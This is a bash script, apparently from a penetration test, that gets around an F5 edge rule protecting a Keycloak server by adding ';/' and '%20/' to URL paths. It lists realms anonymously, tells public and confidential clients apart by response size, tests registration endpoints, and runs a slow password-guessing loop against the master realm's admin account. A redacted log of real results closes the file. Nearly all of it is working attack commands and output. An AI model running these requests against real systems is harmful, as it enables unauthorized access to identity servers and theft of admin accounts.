#!/bin/bash
# Keycloak token 端点 —— 边缘设备(F5)按字面路径 ACL 的矩阵参数绕过（;/ 与 %20/）
# 适用：/auth 前缀部署的 Keycloak，标准 OIDC 路径从公网被切断（HTTP 000/RST，而非 40x）
# 必须：--path-as-is（禁止 curl 归一化路径） + --noproxy '*'（排除本机代理污染）
#
# 用法：
#   HOST=authdev.example.com HOST2=authtst.example.com \
#   REALMS="master spv-digital b2b test dimo" CONF_CLIENT=obi-usuarios \
#   bash keycloak_master_token_path_bypass.sh
set -u
HOST="${HOST:-<KC_HOST>}"
HOST2="${HOST2:-}"
REALMS="${REALMS:-master}"            # 空格分隔
CONF_CLIENT="${CONF_CLIENT:-}"        # 可选：疑似机密客户端，用于存在性 oracle
U="${U:-zz_nonexist_9k}"
P="${P:-zz_invalid}"
CURL=(curl -sS -k --noproxy '*' --path-as-is)

probe() { "${CURL[@]}" -o /dev/null -w 'http=%{http_code} bytes=%{size_download}\n' "$@"; }

echo "== 0) 网络基线（先排除网络/代理问题）=="
probe https://example.com/

echo "== 1) 标准 OIDC 路径（预期被边缘切断：000/RST）=="
probe "https://$HOST/auth/realms/master/protocol/openid-connect/token"

echo "== 2) master realm 元数据（;/ 变体）=="
"${CURL[@]}" -D - "https://$HOST/auth/realms/master;/" | head -20
# 判据：200 + application/json，约 600~700B，含 "realm":"master" 与 public_key / token-service

echo
echo "== 3) token 端点打通验证（无效凭据应得 401 invalid_grant）=="
"${CURL[@]}" -D - \
  -X POST "https://$HOST/auth/realms/master;/protocol/openid-connect/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "client_id=admin-cli&grant_type=password&username=$U&password=$P"
# 判据 A：401 {"error":"invalid_grant",...}（72B）→ 通路成立，凭据错
# 判据 B：200 {"access_token":"..."}          → 直接命中
# 判据 C：000 / 边缘 403 页                    → 本资产不适用

echo
echo "== 4) 备选变体（命中即停）=="
for p in "master;/" "master%20/" "master/;/" "master%3b/"; do
  printf '%-12s ' "$p"
  probe "https://$HOST/auth/realms/$p/protocol/openid-connect/token"
done

echo
echo "== 5) 全量 realm 匿名枚举（元数据 + .well-known）=="
for R in $REALMS; do
  printf 'meta  %-16s ' "$R"
  probe "https://$HOST/auth/realms/$R;/"
done
for R in $REALMS; do
  echo "--- $R grant_types_supported:"
  "${CURL[@]}" "https://$HOST/auth/realms/$R/.well-known/openid-configuration" \
    | grep -o '"grant_types_supported":\[[^]]*\]'
  # 含 "password" ⇒ 该 realm 的公共客户端可做 direct grant 口令核验
  # 同时留意 registration_endpoint（存在不代表可用，见步骤 7）
done

echo
echo "== 6) 客户端类型/存在性 oracle（公共 72B vs 机密 91B）=="
for C in admin-cli ${CONF_CLIENT:+$CONF_CLIENT}; do
  printf 'client=%-20s ' "$C"
  "${CURL[@]}" -o /dev/null -w 'http=%{http_code} bytes=%{size_download}\n' \
    -X POST "https://$HOST/auth/realms/master;/protocol/openid-connect/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "client_id=$C&grant_type=password&username=$U&password=$P"
done
# 72B  invalid_grant                                    → 公共客户端 + direct grant 开启
# 91B  unauthorized_client "Client secret not provided" → 机密客户端（存在）
# 400  unauthorized_client "Invalid client ..."         → 不存在/禁用

echo
echo "== 7) 阴性对照：匿名 DCR 是否仍被边缘封死 =="
for p in "clients-registrations/openid-connect" "clients-registrations;/openid-connect" "openid-connect;/"; do
  printf '%-42s ' "$p"
  "${CURL[@]}" -o /dev/null -w 'http=%{http_code} bytes=%{size_download} type=%{content_type}\n' \
    -X POST "https://$HOST/auth/realms/master;/$p" \
    -H 'Content-Type: application/json' --data '{zzq-malformed'
done
# 200 text/html ~9.8KB "<title>Solicitud Rechazada</title>" = F5 ASM 拦截页
# 000/RST = 直接丢弃
# ⇒ 此处被拦 ≠ DCR 已关闭，只是 WAF 外无法验证 registration policy

echo
echo "== 8) 无频控观察（低速率口令矩阵，1.6s 间隔）=="
for pw in <PW1> <PW2> <PW3>; do
  "${CURL[@]}" -X POST "https://$HOST/auth/realms/master;/protocol/openid-connect/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "client_id=admin-cli&grant_type=password&username=admin&password=$pw" \
    -o /dev/null -w "pw=$pw http=%{http_code} bytes=%{size_download}\n"
  sleep 1.6
done
# 判据：全 401 且 bytes 恒定（本例 72）+ 无 429 + 无 "temporarily disabled" = 无频控面成立
# 注意：这只证明「在线口令核验面」存在，不等于口令正确

echo
echo "== 9) 第二台主机同形复测（多节点共享同一 F5 策略）=="
if [ -n "$HOST2" ]; then
  probe "https://$HOST2/auth/realms/master/protocol/openid-connect/token"
  probe "https://$HOST2/auth/realms/master;/"
  "${CURL[@]}" -o /dev/null -w 'http=%{http_code} bytes=%{size_download}\n' \
    -X POST "https://$HOST2/auth/realms/master;/protocol/openid-connect/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "client_id=admin-cli&grant_type=password&username=$U&password=$P"
fi

# ---------------------------------------------------------------------------
# 原始实测快照（脱敏）
#
# [0] GET https://example.com/                                   → 200（基线）
# [1] GET  /auth/realms/master/protocol/openid-connect/token     → 000  (56) Connection reset by peer
# [2] GET  /auth/realms/master;/                                 → 200 635B {"realm":"master","public_key":"..."}
# [3] POST /auth/realms/master;/protocol/openid-connect/token
#     client_id=admin-cli&grant_type=password&username=zzq_nonexist_9k&password=zzq_invalid
#                                                                → 401 72B  {"error":"invalid_grant","error_description":"Invalid user credentials"}
# [4] 变体 /auth/realms/master%20/protocol/openid-connect/token  → 401 72B（同形）
# [5] GET  /auth/realms/spv-digital/.well-known/openid-configuration → 200 6306B
#     grant_types_supported 含 password；registration_endpoint 指向 /clients-registrations/openid-connect
#     非 master realm（spv-digital/b2b/test/dimo）元数据均 200 匿名可读，account 控制台同样可读
# [6] 客户端 oracle（realm=master / spv-digital）
#     admin-cli     → 401 72B  invalid_grant                                （公共 + direct grant）
#     obi-usuarios  → 401 91B  unauthorized_client "Client secret not provided in request"（机密）
# [7] 匿名 DCR 全变体 → 200 9818B text/html "<title>Solicitud Rechazada</title>"（F5 ASM）或 000/RST
#     /auth/admin/master/console/ → RST；/auth/admin/realms → 401 33B {"error":"HTTP 401 Unauthorized"}
# [8] admin 口令矩阵：两台 × 15 组、间隔 1.6s → 30/30 全 401 size=72 invalid_grant
#     无 429、无 temporarily disabled、响应字节恒定（命中 0）
# [9] 第二台主机（同域 test 环境）逐条同形：标准路径 RST、;/ 与 %20/ 变体 401/72B
# ---------------------------------------------------------------------------